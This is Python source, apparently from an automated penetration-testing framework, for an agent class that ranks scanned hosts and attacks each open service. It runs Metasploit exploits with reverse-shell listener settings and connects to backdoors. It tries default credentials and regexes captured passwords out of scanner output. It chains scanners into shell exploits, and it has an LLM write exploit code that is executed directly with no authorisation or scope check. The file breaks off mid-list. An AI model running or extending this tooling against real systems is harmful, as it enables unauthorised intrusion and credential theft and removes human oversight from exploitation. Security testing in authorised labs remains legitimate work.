import json
import logging
from pathlib import Path
from typing import Dict, List, Any, Optional
from datetime import datetime

from apfa_agent.core.llm_client import UniversalLLMClient
from apfa_agent.core.executor import CowboyExecutor
from apfa_agent.llm_ranker import LLMRanker
from apfa_agent.tool_manager import ToolManager
from apfa_agent.rag_manager import RAGManager
from apfa_agent.msf_wrapper import MetasploitWrapper
from apfa_agent.prompts import (
    SYSTEM_PROMPT, RAG_CONTEXT_PROMPT, ERROR_RETRY_PROMPT,
    LLM_FALLBACK_PROMPT, MYSQL_EXPLOIT_PROMPT, GHOSTCAT_EXPLOIT_PROMPT,
    NFS_EXPLOIT_PROMPT, X11_EXPLOIT_PROMPT, SMTP_EXPLOIT_PROMPT, RPC_EXPLOIT_PROMPT
)
from apfa_agent.report_generator import ReportGenerator
from apfa_agent.proof_generator import ProofGenerator, ProofValidator
from apfa_agent.utils.connectivity import (
    verify_target_before_attack,
    clear_connectivity_cache,
    get_connectivity_cache_stats
)

logger = logging.getLogger(__name__)

class SmartTriageAgent:
    """
    Agent mode (Smart Triage).
    Executes attacks sequentially based on LLM ranking.
    """
    
    def __init__(self, config_path: str = "apfa_agent/config/agent_config.yaml", config: Optional[Dict] = None):
        # Load config
        import yaml
        if config:
            self.config = config
        elif Path(config_path).exists():
            with open(config_path) as f:
                self.config = yaml.safe_load(f)
        else:
            # Try resolving path relative to project root or current file if needed
            # But prefer explicit config passed in
            logger.warning(f"Config file not found at {config_path}, using defaults")
            self.config = {}
        
        # Initialize components
        self.llm_client = UniversalLLMClient(config=self.config)
        self.executor = CowboyExecutor(config=self.config.get('execution', {'require_vm': False}))
        self.ranker = LLMRanker(ranking_strategy="easy_first")
        
        # Initialize Metasploit wrapper
        try:
            msf_config = self.config.get('metasploit', {})
            if msf_config.get('enabled', False):
                print("Initializing Metasploit wrapper...")
                # Use config_path if it exists, otherwise let MSF wrapper use default
                if config_path and Path(config_path).exists():
                    self.msf_wrapper = MetasploitWrapper(config_path=config_path)
                else:
                    self.msf_wrapper = MetasploitWrapper()
                print("✓ Metasploit integration enabled")
            else:
                self.msf_wrapper = None
                logger.info("Metasploit integration disabled")
        except Exception as e:
            logger.warning(f"Failed to initialize Metasploit: {e}")
            self.msf_wrapper = None
        
        # Initialize ToolManager with MSF wrapper
        self.tool_manager = ToolManager(msf_wrapper=self.msf_wrapper)
        self.rag_manager = RAGManager() # Assuming it exists
        self.report_generator = ReportGenerator("data/agent_results")

    def run(self, classified_json_path: Optional[str] = None, nmap_results: Optional[Dict] = None):
        """
        Run the Smart Triage process.
        """
        print("🚀 Starting Smart Triage (Agent mode)...")
        
        # Clear connectivity cache at start of new run to ensure fresh checks
        clear_connectivity_cache()
        logger.info("Connectivity cache cleared for new agent run")
        
        # 1. Rank Targets
        if classified_json_path:
            targets = self.ranker.rank_targets(classified_json_path)
        elif nmap_results:
            # Convert Nmap results to target list
            print("Converting Nmap results to target list...")
            targets = []
            for host in nmap_results.get('hosts', []):
                for svc in host.get('services', []):
                    if svc.get('state') != 'open':
                        continue
                        
                    product = svc.get('product', '')
                    version = svc.get('version', '')
                    pn = f"{product} {version}".strip()
                    if not pn:
                        pn = svc.get('service', 'unknown')
                        
                    target = {
                        'ip': host['ip'],
                        'port': svc['port'],
                        'service': svc['service'],
                        'version': version,
                        'protocol': svc.get('protocol', 'tcp'),
                        'os': host.get('os', 'unknown'),  # Add OS for exploit filtering
                        'original': {
                            'pn': pn,
                            'name': pn,
                            'cvss': 5.0 # Default priority if unknown
                        }
                    }
                    targets.append(target)
            
            targets = self.ranker.rank_list(targets)
        else:
            print("Error: No targets provided (neither APFA file nor Nmap results)")
            return []

        # Filter and limit targets
        # 1. Filter out informational vulnerabilities (CVSS=0) unless explicitly allowed
        # Nessus files often contain many Info items which we don't want to exploit
        filtered_targets = []
        for t in targets:
            cvss = t.get('original', {}).get('cvss', 0)
            # Keep if CVSS > 0 OR if it's a manually mapped target (from Nmap) which defaults to 5.0
            if cvss > 0:
                filtered_targets.append(t)
        
        if len(filtered_targets) < len(targets):
            print(f"ℹ️  Filtered {len(targets) - len(filtered_targets)} informational items (CVSS 0)")
            targets = filtered_targets

        # 2. Apply max_steps limit
        max_steps = self.config.get('agent', {}).get('max_steps', 50)
        if len(targets) > max_steps:
            print(f"⚠️  Limiting targets to top {max_steps} (configured max_steps)")
            targets = targets[:max_steps]

        print(f"📋 Found {len(targets)} targets to attack.")
        
        # Deduplicate targets based on (ip, port, service)
        # This prevents attacking the same service multiple times if multiple vulnerabilities map to it
        unique_targets = []
        seen_services = set()
        
        for t in targets:
            # Create a unique key for the service instance
            # Use service signature if available, otherwise just port
            service_key = f"{t['ip']}:{t['port']}:{t['service']}"
            
            if service_key not in seen_services:
                seen_services.add(service_key)
                unique_targets.append(t)
            else:
                # If we have a duplicate, check if this one has better info (e.g. specific CVE)
                # For now, we just skip duplicates to avoid redundancy
                pass
                
        if len(unique_targets) < len(targets):
            print(f"ℹ️  Deduplicated targets: {len(targets)} -> {len(unique_targets)} unique services")
            targets = unique_targets
        
        results = []
        
        for i, target in enumerate(targets):
            vuln_name = target.get('original', {}).get('name', 'Unknown')
            print(f"\n[{i+1}/{len(targets)}] Attacking {target['ip']}:{target['port']} ({target['service']})")
            if vuln_name and vuln_name != 'Unknown':
                print(f"  🎯 Vulnerability: {vuln_name}")
            
            # Pre-flight connectivity check
            print("  🔍 Checking target connectivity...")
            connectivity_timeout = self.config.get('connectivity_timeout', 5)
            is_reachable, connectivity_msg = verify_target_before_attack(
                target['ip'], int(target['port']), timeout=connectivity_timeout
            )
            
            if not is_reachable:
                print(f"  ❌ Target unreachable: {connectivity_msg}")
                print("  ⏭️  Skipping to next target...")
                
                # If this is the first failure for this IP, it's a real check
                # If cached, we skip quickly without redundant network operations
                if "(cached)" in connectivity_msg:
                    print(f"  ℹ️  Using cached result - already known to be unreachable")
                
                result_entry = {
                    'target': target,
                    'success': False,
                    'details': {
                        'status': 'target_unreachable',
                        'error': connectivity_msg,
                        'output': f"Target {target['ip']}:{target['port']} is not reachable. Please verify:\n- VM/target is online\n- Network connectivity\n- Correct IP/port"
                    },
                    'timestamp': datetime.now().isoformat()
                }
                results.append(result_entry)
                continue
            
            print(f"  ✓ Target is reachable, proceeding with attack...")
            
            # 2. Check if we have a cached skill or MSF module
            # In Agent mode, we might still want to use known tools if available
            # But the prompt emphasizes "Execute attacks sequentially" and "Use RAG".
            # It doesn't explicitly say "ignore MSF/Cache", but "Use LLMRanker... Execute attacks".
            # I'll assume we try LLM generation primarily, but maybe check MSF first?
            # The prompt says "Execute attacks sequentially... Use RAG to inject similar past exploits".
            # This implies LLM generation.
            
            success, details = self._attack_target(target)
            
            result_entry = {
                'target': target,
                'success': success,
                'details': details,
                'timestamp': datetime.now().isoformat()
            }
            results.append(result_entry)
            
            if success:
                print("✅ SUCCESS!")
            else:
                print("❌ FAILED.")
                
        # 3. Generate Report using shared report generator
        # NOTE: nmap_results might be None if using APFA data directly
        # We pass nmap_results even if None - report generator handles it
        report = self.report_generator.generate_agent_report(
            config=self.config,
            results=results,
            nmap_results=nmap_results
        )
        
        # Show connectivity cache statistics
        cache_stats = get_connectivity_cache_stats()
        print("\n📊 Connectivity Check Statistics:")
        print(f"   • Unique IPs checked: {cache_stats['total_ips']}")
        print(f"   • Total ports checked: {cache_stats['total_ports_checked']}")
        print(f"   • Cache hits saved: {cache_stats['total_ports_checked'] - cache_stats['total_ips']} redundant checks")
        
        print("\n🏁 Smart Triage completed.")
        return results

    def _attack_target(self, target: Dict) -> tuple[bool, Dict]:
        """
        Attack a single target using multi-tier approach:
        0. NSE Pre-Validation (if enabled)
        1. Check cached skills
        2. Try Metasploit modules (if available)
        3. Generate new exploit via LLM
        """
        # target['service'] now contains the full service_signature (product + version)
        service_sig = target['service']
        target_ip = target['ip']
        port = int(target['port'])
        vuln_name = target.get('original', {}).get('name', 'Unknown')
        
        # Step 0: NSE Pre-Validation
        nse_config = self.config.get('nse', {})
        if nse_config.get('enabled', False) and nse_config.get('use_pre_validation', True):
            print(f"  🔍 Running NSE pre-validation scan...")
            
            # Import NSE tool
            from apfa_agent.llm_tools import run_nmap_vuln_scan
            
            # Select appropriate NSE scripts based on service
            service_lower = target['service'].lower()
            script_mappings = nse_config.get('script_mappings', {})
            
            # 1. Try exact match with current service name (e.g. "ftp")
            nse_scripts = script_mappings.get(service_lower)
            
            # 2. If not found, try using the base service name from original data (e.g. "ftp" from "vsftpd 2.3.4")
            if not nse_scripts and 'original' in target and 'service' in target['original']:
                base_service = target['original']['service'].lower()
                nse_scripts = script_mappings.get(base_service)
                if nse_scripts:
                    print(f"     • Mapped '{service_lower}' to '{base_service}' for NSE scripts")

            # 3. If still not found, try to find a key that is part of the service name
            if not nse_scripts:
                for key in script_mappings:
                    if key in service_lower:
                        nse_scripts = script_mappings[key]
                        print(f"     • Matched '{key}' in '{service_lower}' for NSE scripts")
                        break
            
            # 4. Fallback to 'vuln' category
            if not nse_scripts:
                nse_scripts = 'vuln'
                print(f"     • No specific NSE scripts found, using generic 'vuln' category")
            
            # Run NSE scan
            nse_result = run_nmap_vuln_scan(
                target_ip=target_ip,
                target_port=port,
                scripts=nse_scripts,
                timeout=nse_config.get('timeout', 60)
            )
            
            # Handle results
            if nse_result.get('error'):
                print(f"  ⚠️  NSE scan error: {nse_result['error']}")
                # Don't block exploitation on NSE errors - continue with normal flow
            elif nse_result.get('vulnerable'):
                # SUCCESS: Enrich target with NSE intelligence
                print(f"  ✅ NSE confirmed vulnerability!")
                target['nse_validated'] = True
                target['nse_result'] = nse_result
                
                # Update version if NSE found more accurate info
                if nse_result.get('service', {}).get('version'):
                    detected_version = nse_result['service']['version']
                    if detected_version and detected_version != target.get('version'):
                        print(f"     • Detected version: {detected_version}")
                        target['version'] = detected_version
                        # Update service signature with new version
                        service_sig = f"{target['service']} {detected_version}".strip()
                
                # Log vulnerabilities
                for vuln in nse_result.get('vulnerabilities', []):
                    if vuln.get('vulnerable'):
                        print(f"     • {vuln['script']}: {vuln['severity'].upper()}")
                        if vuln.get('cves'):
                            print(f"       CVEs: {', '.join(vuln['cves'])}")
            else:
                # NSE found no vulnerabilities, but don't block - we may have manual exploits
                print(f"  ⚠️  NSE found no vulnerabilities, but will try known exploits anyway")
                target['nse_validated'] = False
                target['nse_result'] = nse_result
        
        # Step 1: Decide which exploitation method to use
        print(f"  🔍 Determining best exploitation method...")
        target_os = target.get('os', 'unknown')
        
        # If OS is unknown, try to infer from service signature
        if target_os == 'unknown':
            sig_lower = service_sig.lower()
            if 'linux' in sig_lower or 'ubuntu' in sig_lower or 'debian' in sig_lower or 'unix' in sig_lower:
                target_os = 'Linux'
            elif 'windows' in sig_lower or 'microsoft' in sig_lower:
                target_os = 'Windows'
            elif 'freebsd' in sig_lower or 'openbsd' in sig_lower:
                target_os = 'Unix'
        
        exploit_method, exploit_data = self.tool_manager.get_exploit_method(service_sig, port=port, target_os=target_os)
        
        # Step 2: Execute based on method
        result = None
        
        if exploit_method == "cached_script" and exploit_data:
            # Use cached exploit code
            print(f"  ⚡ Using cached exploit from skill library")
            code = exploit_data.get('code', '')
            result = self.executor.execute(code, target_ip, port)
            
            # Update skill library stats
            self.tool_manager.add_skill(
                service_signature=service_sig,
                skill_type='cached_script',
                code=code,
                port=port,
                success=result['success']
            )
            
        elif exploit_method == "metasploit" and self.msf_wrapper and exploit_data:
            # Use Metasploit module
            print(f"  🔫 Using Metasploit module: {exploit_data.get('module', 'unknown')}")
            result = self._execute_msf_module(target_ip, port, service_sig, exploit_data)
            
            # Save successful MSF module usage
            if result and result['success'] and self.msf_wrapper and exploit_data:
                self.msf_wrapper.save_successful_module(
                    service_signature=service_sig,
                    module=exploit_data.get('module', ''),
                    success=True
                )
                
                # Also add to skill library for future reference
                self.tool_manager.add_skill(
                    service_signature=service_sig,
                    skill_type='metasploit',
                    module=exploit_data.get('module'),
                    port=port,
                    success=True
                )
            
        else:
            # Generate new exploit via LLM
            print(f"  🤖 Generating new exploit via LLM")
            
            # 1. RAG Context
            rag_results = self.rag_manager.retrieve_similar(service_sig)
            rag_context = "\n".join([f"- {r['service']}: {r['code'][:100]}..." for r in rag_results])
            
            # 2. Construct Prompt
            prompt = f"{SYSTEM_PROMPT}\n\n"
            if rag_context:
                prompt += RAG_CONTEXT_PROMPT.format(
                    rag_context=rag_context,
                    target_ip=target_ip,
                    port=port,
                    service=service_sig,
                    version=target.get('version', ''),
                    target_os=target.get('os', 'unknown'),
                    vulnerability=vuln_name
                )
            else:
                prompt += f"Target: {target_ip}\nPort: {port}\nService: {service_sig}\nVulnerability: {vuln_name}\n"
                
            # 3. Generate Code (with tool calling enabled)
            target_info = {
                'service': service_sig.split()[0] if service_sig else '',
                'version': target.get('version', ''),
                'port': port,
                'cve': target.get('cve')  # If CVE is available from classifier
            }
            code = self.llm_client.generate_code(prompt, target_info=target_info, use_tools=True)
            
            # 4. Execute
            result = self.executor.execute(code, target_ip, port)
            
            # 5. Save to skill library if successful
            if result['success']:
                self.tool_manager.add_skill(
                    service_signature=service_sig,
                    skill_type='generated_script',
                    code=code,
                    port=port,
                    success=True
                )
                
                # Add to RAG database
                self.rag_manager.add_exploit(
                    service=service_sig,
                    port=port,
                    code=code,
                    success=True
                )
        
        # Step 3: Retry logic if failed (only for LLM-generated exploits)
        if not result['success'] and result['status'] != 'security_violation' and exploit_method == "generate_new":
            print("  ⚠️  First attempt failed, retrying with error feedback...")
            retry_prompt = ERROR_RETRY_PROMPT.format(error=result.get('output', 'Unknown error'))
            target_info = {
                'service': service_sig.split()[0] if service_sig else '',
                'version': target.get('version', ''),
                'port': port,
                'cve': target.get('cve')
            }
            code = self.llm_client.generate_code(retry_prompt, target_info=target_info, use_tools=False)
            result = self.executor.execute(code, target_ip, port)
            
            # Update skill library with retry result
            if result['success']:
                self.tool_manager.add_skill(
                    service_signature=service_sig,
                    skill_type='generated_script',
                    code=code,
                    port=port,
                    success=True
                )
            
        return result['success'], result
    
    def _execute_msf_module(self, target_ip: str, port: int, service_sig: str, module_data: Dict) -> Dict:
        """
        Execute a Metasploit module against the target.
        
        Args:
            target_ip: Target IP address
            port: Target port
            service_sig: Service signature (for logging)
            module_data: Module information from MSF wrapper
            
        Returns:
            Execution result dictionary
        """
        if not self.msf_wrapper or not self.msf_wrapper.client:
            return {
                'success': False,
                'status': 'msf_unavailable',
                'error': 'Metasploit is not available or not connected',
                'output': 'Cannot execute MSF module: Metasploit RPC not connected'
            }
        
        module_path = module_data.get('module', '')
        payload = module_data.get('payload', None)  # Let MSF wrapper auto-select
        
        # Check for preferred payloads list in config
        preferred_payloads = module_data.get('payloads', [])
        if preferred_payloads and not payload:
            payload = preferred_payloads  # Pass list to MSF wrapper for iteration
        
        print(f"    • Module: {module_path}")
        print(f"    • Payload: {payload or 'auto-select'}")
        print(f"    • Target: {target_ip}:{port}")
        
        # Prepare options
        options = {
            'RHOSTS': target_ip,
            'RHOST': target_ip,
            'RPORT': str(port),
            'LHOST': self._get_local_ip(target_ip),  # Pass target IP for routing
            'LPORT': '4444'  # Default listener port
        }
        
        # Add extra options from module_data if available
        if 'options' in module_data:
            options.update(module_data['options'])
        
        # Check for direct_connect (backdoor ports like 1524)
        if module_data.get('direct_connect'):
            print(f"    🚪 Direct connect mode - connecting to backdoor on port {port}")
            result = self.msf_wrapper._direct_connect_backdoor(target_ip, port)
        else:
            # Execute the module
            result = self.msf_wrapper.run_exploit(module_path, options, payload=payload)
        
        # Format output for consistency with CowboyExecutor
        if result.get('success'):
            output = f"STATUS: SUCCESS\n"
            output += f"EXPLOIT: {module_path}\n"
            output += f"PAYLOAD: {payload}\n"
            output += f"SESSION: {result.get('session_id', 'N/A')}\n"
            output += result.get('output', '')
            
            # Try to interact with session for evidence
            if result.get('session_id'):
                session_output = self._collect_msf_session_evidence(result['session_id'], target_ip=target_ip)
                output += f"\n{session_output}"
            elif result.get('session_type') == 'auxiliary':
                # For auxiliary modules, save the captured output as evidence
                evidence_dir = Path("data/agent_results/evidence")
                evidence_dir.mkdir(parents=True, exist_ok=True)
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                evidence_file = evidence_dir / f"auxiliary_{module_path.replace('/', '_')}_{timestamp}.txt"
                
                # Collect additional evidence for specific services
                additional_evidence = ""
                
                # NFS: Also run showmount for comprehensive evidence
                if 'nfs' in module_path.lower():
                    try:
                        print(f"    🔍 Collecting NFS exports via showmount...")
                        nfs_evidence = self.msf_wrapper.collect_nfs_evidence(target_ip)
                        if nfs_evidence.get('nfs_exports'):
                            additional_evidence += "\n=== NFS EXPORTS (showmount -e) ===\n"
                            additional_evidence += nfs_evidence['nfs_exports']
                            if nfs_evidence.get('world_readable'):
                                additional_evidence += "\n⚠️  WARNING: World-readable exports detected!\n"
                            print(f"    ✅ NFS exports found!")
                        elif nfs_evidence.get('error'):
                            additional_evidence += f"\n[NFS showmount: {nfs_evidence['error']}]\n"
                            print(f"    ⚠️  NFS showmount: {nfs_evidence['error']}")
                        else:
                            additional_evidence += "\n[NFS showmount returned no exports]\n"
                            print(f"    ⚠️  NFS showmount returned no exports")
                    except Exception as e:
                        additional_evidence += f"\n[NFS showmount failed: {e}]\n"
                        print(f"    ❌ NFS showmount failed: {e}")
                
                with open(evidence_file, 'w') as f:
                    f.write(f"Module: {module_path}\n")
                    f.write(f"Target: {target_ip}:{port}\n")
                    f.write(f"Timestamp: {datetime.now().isoformat()}\n")
                    f.write("\n=== MODULE OUTPUT ===\n")
                    f.write(result.get('output', ''))
                    if additional_evidence:
                        f.write(additional_evidence)
                
                print(f"    📁 Evidence saved: {evidence_file}")
                output += f"\n[Evidence saved to {evidence_file}]"
                
                # =============================================================
                # EXPLOIT CHAINING: Try to get shell after successful scanner
                # =============================================================
                scanner_output = result.get('output', '')
                chain_result = self.msf_wrapper.run_exploit_chain(
                    scanner_module=module_path,
                    scanner_output=scanner_output,
                    target_ip=target_ip,
                    port=port,
                    service_sig=service_sig
                )
                
                if chain_result and chain_result.get('success'):
                    # Chain exploit succeeded - we got a shell!
                    output += f"\n\n=== EXPLOIT CHAIN RESULT ===\n"
                    output += chain_result.get('output', '')
                    
                    # Update result to reflect the shell we obtained
                    return {
                        'success': True,
                        'status': 'success',
                        'output': output,
                        'session_id': chain_result.get('session_id'),
                        'session_type': chain_result.get('session_type', 'shell'),
                        'exploit_method': 'metasploit_chain',
                        'module': module_path,
                        'chained_to': chain_result.get('chained_from'),
                        'chain_description': chain_result.get('chain_description'),
                        'timestamp': datetime.now().isoformat()
                    }
                elif chain_result:
                    # Chain was attempted but failed
                    output += f"\n\n=== EXPLOIT CHAIN ATTEMPTED ===\n"
                    output += f"Chain description: {chain_result.get('chain_description', 'Unknown')}\n"
                    output += f"Result: {chain_result.get('output', 'Failed')}\n"
            
            # =============================================================
            # IMPORTANT: Auxiliary scanner success != EXPLOITED
            # Only mark as true success if we got a session (shell)
            # Scanner-only success is CREDENTIALS_FOUND or INFO_GATHERED
            # =============================================================
            is_auxiliary = 'auxiliary/' in module_path or 'scanner/' in module_path
            got_session = result.get('session_id') is not None
            
            if is_auxiliary and not got_session:
                # Scanner worked but no shell - try LLM fallback for RCE
                print(f"    ℹ️  Auxiliary scanner completed (no shell obtained)")
                
                # =============================================================
                # LLM FALLBACK: Try to generate custom exploit for shell access
                # =============================================================
                llm_result = self._try_llm_fallback_exploit(
                    target_ip=target_ip,
                    port=port,
                    service_sig=service_sig,
                    scanner_output=output,
                    module_path=module_path
                )
                
                if llm_result and llm_result.get('success') and llm_result.get('is_exploited'):
                    # LLM exploit worked! Return the successful result
                    print(f"    🎉 LLM fallback exploit succeeded!")
                    return llm_result
                
                # LLM didn't get shell either, return scanner result
                return {
                    'success': True,  # Module ran successfully
                    'status': 'credentials_found' if 'login' in module_path else 'info_gathered',
                    'output': output,
                    'session_id': None,
                    'session_type': 'auxiliary',  # Mark as auxiliary (no shell)
                    'exploit_method': 'metasploit_scanner',
                    'module': module_path,
                    'is_exploited': False,  # NOT a real exploit
                    'llm_fallback_attempted': llm_result is not None,
                    'timestamp': datetime.now().isoformat()
                }
            
            return {
                'success': True,
                'status': 'success',
                'output': output,
                'session_id': result.get('session_id'),
                'exploit_method': 'metasploit',
                'module': module_path,
                'is_exploited': got_session,  # True only if we got shell
                'timestamp': datetime.now().isoformat()
            }
        else:
            # =============================================================
            # FALLBACK: Try direct enumeration when scanner itself fails
            # This handles cases like MySQL "invalid packet" protocol issues
            # =============================================================
            fallback_result = None
            
            # Check if this module has a fallback_action for scanner failures
            chain = self.msf_wrapper.get_exploit_chain(module_path, "", "")
            if chain and chain.get('fallback_action'):
                fallback_action = chain['fallback_action']
                print(f"    🔄 Scanner failed, trying direct fallback: {fallback_action}")
                
                # Get default credentials for the service
                default_creds = chain.get('default_creds', [(None, None)])
                username, password = default_creds[0] if default_creds else (None, None)
                
                if fallback_action == 'mysql_enumerate':
                    fallback_result = self.msf_wrapper._mysql_enumerate(target_ip, port, username, password)
                elif fallback_action == 'postgres_enumerate':
                    fallback_result = self.msf_wrapper._postgres_enumerate(target_ip, port, username, password)
                elif fallback_action == 'vnc_verify_access':
                    default_pass = chain.get('default_password', 'password')
                    fallback_result = self.msf_wrapper._vnc_verify_access(target_ip, port, default_pass)
                elif fallback_action == 'rmi_enumerate':
                    # For RMI, the scanner output itself is evidence
                    fallback_result = {
                        'success': True,
                        'output': f"=== Java RMI Service Detected ===\nService on port {port}\n[!] MSF scanner failed but service is present.",
                        'session_id': None,
                        'session_type': 'rmi_enumerated'
                    }
                    
                if fallback_result and fallback_result.get('success'):
                    output = f"STATUS: SUCCESS\n"
                    output += f"MODULE: {module_path} (fallback: {fallback_action})\n"
                    output += fallback_result.get('output', '')
                    
                    # Determine if fallback result indicates credentials found vs just enumeration
                    got_session = fallback_result.get('session_id') is not None
                    has_creds = 'AUTHENTICATION SUCCESSFUL' in fallback_result.get('output', '') or \
                               'access confirmed' in fallback_result.get('output', '').lower()
                    
                    return {
                        'success': True,
                        'status': 'credentials_found' if has_creds else 'info_gathered',
                        'output': output,
                        'session_id': fallback_result.get('session_id'),
                        'session_type': fallback_result.get('session_type', 'enumerated'),
                        'exploit_method': 'metasploit_fallback',
                        'module': module_path,
                        'fallback_action': fallback_action,
                        'is_exploited': got_session,  # Only true if we got shell
                        'timestamp': datetime.now().isoformat()
                    }
            
            # =============================================================
            # LLM FALLBACK: When MSF module fails completely, try LLM
            # =============================================================
            print(f"    🤖 MSF failed, trying LLM fallback exploit...")
            llm_result = self._try_llm_fallback_exploit(
                target_ip=target_ip,
                port=port,
                service_sig=service_sig,
                scanner_output=result.get('output', ''),
                module_path=module_path
            )
            
            if llm_result and llm_result.get('success') and llm_result.get('is_exploited'):
                print(f"    🎉 LLM fallback exploit succeeded after MSF failure!")
                return llm_result
            
            return {
                'success': False,
                'status': 'failed',
                'error': result.get('error', 'Unknown MSF error'),
                'output': f"STATUS: FAILED\nMetasploit module failed: {result.get('error', 'Unknown error')}",
                'exploit_method': 'metasploit',
                'module': module_path,
                'llm_fallback_attempted': llm_result is not None,
                'timestamp': datetime.now().isoformat()
            }
    
    def _try_llm_fallback_exploit(self, target_ip: str, port: int, service_sig: str, 
                                   scanner_output: str, module_path: str) -> Optional[Dict]:
        """
        Try to generate and execute a custom exploit via LLM when MSF scanner
        succeeded but didn't get a shell.
        
        This is particularly useful for:
        - MySQL (when MSF UDF fails due to protocol issues)
        - Ghostcat/AJP (file read to RCE chain)
        - NFS (SSH key injection)
        - X11 (keyboard injection)
        
        Args:
            target_ip: Target IP address
            port: Target port
            service_sig: Service signature
            scanner_output: Output from the MSF scanner
            module_path: The MSF module that was used
            
        Returns:
            Exploit result dict or None if LLM fallback is not applicable
        """
        # Check if LLM client is available
        if not self.llm_client:
            print(f"    ⚠️  LLM client not available for fallback")
            return None
        
        # Determine if this service is worth trying LLM exploitation
        service_lower = service_sig.lower()
        llm_exploitable_services = {
            'mysql': ['mysql', '3306'],
            'postgresql': ['postgres', '5432'],
            'ajp': ['ajp', 'ghostcat', 'jserv', '8009'],
            'nfs': ['nfs', '2049'],
            'x11': ['x11', '6000'],
            'smtp': ['smtp', 'postfix', 'exim', '25'],
            'rpc': ['rpcbind', 'rpc', '111'],
        }
        
        # Check if service matches any LLM-exploitable category
        service_type = None
        for stype, keywords in llm_exploitable_services.items():
            for kw in keywords:
                if kw in service_lower or str(port) == kw:
                    service_type = stype
                    break
            if service_type:
                break
        
        if not service_type:
            # Not a service we have LLM prompts for
            print(f"    ℹ️  No LLM fallback available for: {service_sig}")
            return None
        
        print(f"    🤖 Attempting LLM-generated exploit for {service_type}...")
        
        # Extract credentials from scanner output first (needed for hardcoded exploits)
        credentials = "None found"
        import re
        cred_patterns = [
            r'Login Successful[:\s]+(\S+):(\S*)',
            r'SUCCESSFUL[:\s]+(\S+):(\S*)',
            r'credentials?[:\s]+(\S+)[:/](\S*)',
            r'username[:\s]+(\S+).*password[:\s]+(\S*)',
            r'(\w+):([\w\S]*)\s+success',
        ]
        for pattern in cred_patterns:
            match = re.search(pattern, scanner_output, re.IGNORECASE)
            if match:
                credentials = f"{match.group(1)}:{match.group(2) or '(empty)'}"
                break
        
        # Try LLM-generated exploit FIRST with new structured prompts
        # Hardcoded exploits are used as fallback if LLM fails
        use_hardcoded_first = False  # Set to True to prefer hardcoded exploits
        
        if use_hardcoded_first:
            # First, try hardcoded exploits for known services (more reliable than LLM)
            hardcoded_code = self._get_hardcoded_exploit(service_type, target_ip, port, credentials)
            if hardcoded_code:
                print(f"    📦 Using hardcoded {service_type} exploit...")
                result = self.executor.execute(hardcoded_code, target_ip, port)
                output = result.get('output', '')
                
                success_indicators = ['status: success', 'uid=', 'root:', '/etc/passwd', 
                                      'shell obtained', 'connected', 'authenticated']
                got_success = any(ind in output.lower() for ind in success_indicators)
                
                if result.get('success') or got_success:
                    print(f"    ✅ Hardcoded {service_type} exploit succeeded!")
                    return {
                        'success': True,
                        'status': 'success', 
                        'output': output,
                        'session_id': None,
                        'session_type': 'hardcoded_exploit',
                        'exploit_method': 'hardcoded_fallback',
                        'module': f'hardcoded_{service_type}',
                        'is_exploited': True,
                        'timestamp': datetime.now().isoformat()
                    }
                else:
                    print(f"    ⚠️  Hardcoded exploit output: {output[:150]}...")
        
        # LLM fallback - select appropriate prompt based on service type
        if service_type == 'mysql':
            prompt = MYSQL_EXPLOIT_PROMPT.format(
                username=credentials.split(':')[0] if ':' in credentials else 'root',
                password=credentials.split(':')[1] if ':' in credentials else '',
                target_ip=target_ip,
                port=port
            )
        elif service_type == 'ajp':
            prompt = GHOSTCAT_EXPLOIT_PROMPT.format(
                target_ip=target_ip,
                port=port
            )
        elif service_type == 'nfs':
            # Extract exports from scanner output
            exports = "/"
            export_match = re.search(r'(/\S+)', scanner_output)
            if export_match:
                exports = export_match.group(1)
            prompt = NFS_EXPLOIT_PROMPT.format(
                target_ip=target_ip,
                port=port,
                exports=exports
            )
        elif service_type == 'x11':
            prompt = X11_EXPLOIT_PROMPT.format(
                target_ip=target_ip,
                port=port
            )
        elif service_type == 'smtp':
            # SMTP user enumeration - use direct code prompt
            prompt = SMTP_EXPLOIT_PROMPT.format(
                target_ip=target_ip,
                port=port
            )
        elif service_type == 'rpc':
            # RPC enumeration - use direct code prompt
            prompt = RPC_EXPLOIT_PROMPT.format(
                target_ip=target_ip
            )
        else:
            # Generic fallback prompt
            prompt = LLM_FALLBACK_PROMPT.format(
                scanner_output=scanner_output[:2000],  # Truncate long output
                target_ip=target_ip,
                port=port,
                service=service_sig,
                credentials=credentials
            )
        
        # Check if prompt itself is valid Python code (for direct code prompts)
        prompt_is_code = prompt.strip().startswith('import ')
        
        try:
            # Generate exploit code via LLM
            target_info = {
                'service': service_type,
                'version': service_sig,
                'port': port,
                'cve': None
            }
            
            raw_output = self.llm_client.generate_code(prompt, target_info=target_info, use_tools=True)
            
            if not raw_output or len(raw_output) < 50:
                # If prompt is already valid code, use it directly
                if prompt_is_code:
                    print(f"    📦 Using direct code prompt (LLM returned empty)")
                    code = prompt
                else:
                    print(f"    ⚠️  LLM returned empty or invalid code")
                    return None
            else:
                # Extract actual Python code from LLM output
                # Many LLMs output chain-of-thought reasoning before the code
                code = self._extract_python_code(raw_output)
                
                if not code or len(code) < 30:
                    # If prompt is already valid code, use it directly
                    if prompt_is_code:
                        print(f"    📦 Using direct code prompt (extraction failed)")
                        code = prompt
                    else:
                        print(f"    ⚠️  Could not extract valid Python code from LLM output")
                        print(f"    📄 Raw output preview: {raw_output[:150]}...")
                        return None
            
            # Validate syntax before execution
            syntax_error = self._validate_python_syntax(code)
            if syntax_error:
                print(f"    ⚠️  LLM code has syntax error: {syntax_error}")
                # Try to fix common issues
                fixed_code = self._fix_common_code_issues(code, syntax_error)
                if fixed_code:
                    syntax_error2 = self._validate_python_syntax(fixed_code)
                    if not syntax_error2:
                        print(f"    🔧 Auto-fixed syntax error")
                        code = fixed_code
                    else:
                        # If prompt is already valid code, use it as final fallback
                        if prompt_is_code and not self._validate_python_syntax(prompt):
                            print(f"    📦 Using direct code prompt (auto-fix failed)")
                            code = prompt
                        else:
                            print(f"    ❌ Could not auto-fix: {syntax_error2}")
                            return None
                else:
                    # If prompt is already valid code, use it as final fallback
                    if prompt_is_code and not self._validate_python_syntax(prompt):
                        print(f"    📦 Using direct code prompt (fix failed)")
                        code = prompt
                    else:
                        return None
            
            print(f"    📝 LLM generated {len(raw_output)} bytes, extracted {len(code)} bytes of Python code")
            
            # Execute the generated exploit
            result = self.executor.execute(code, target_ip, port)
            
            # Check output for success indicators even if executor didn't flag it
            output = result.get('output', '')
            
            # Extended success indicators for LLM-generated exploits
            success_indicators = [
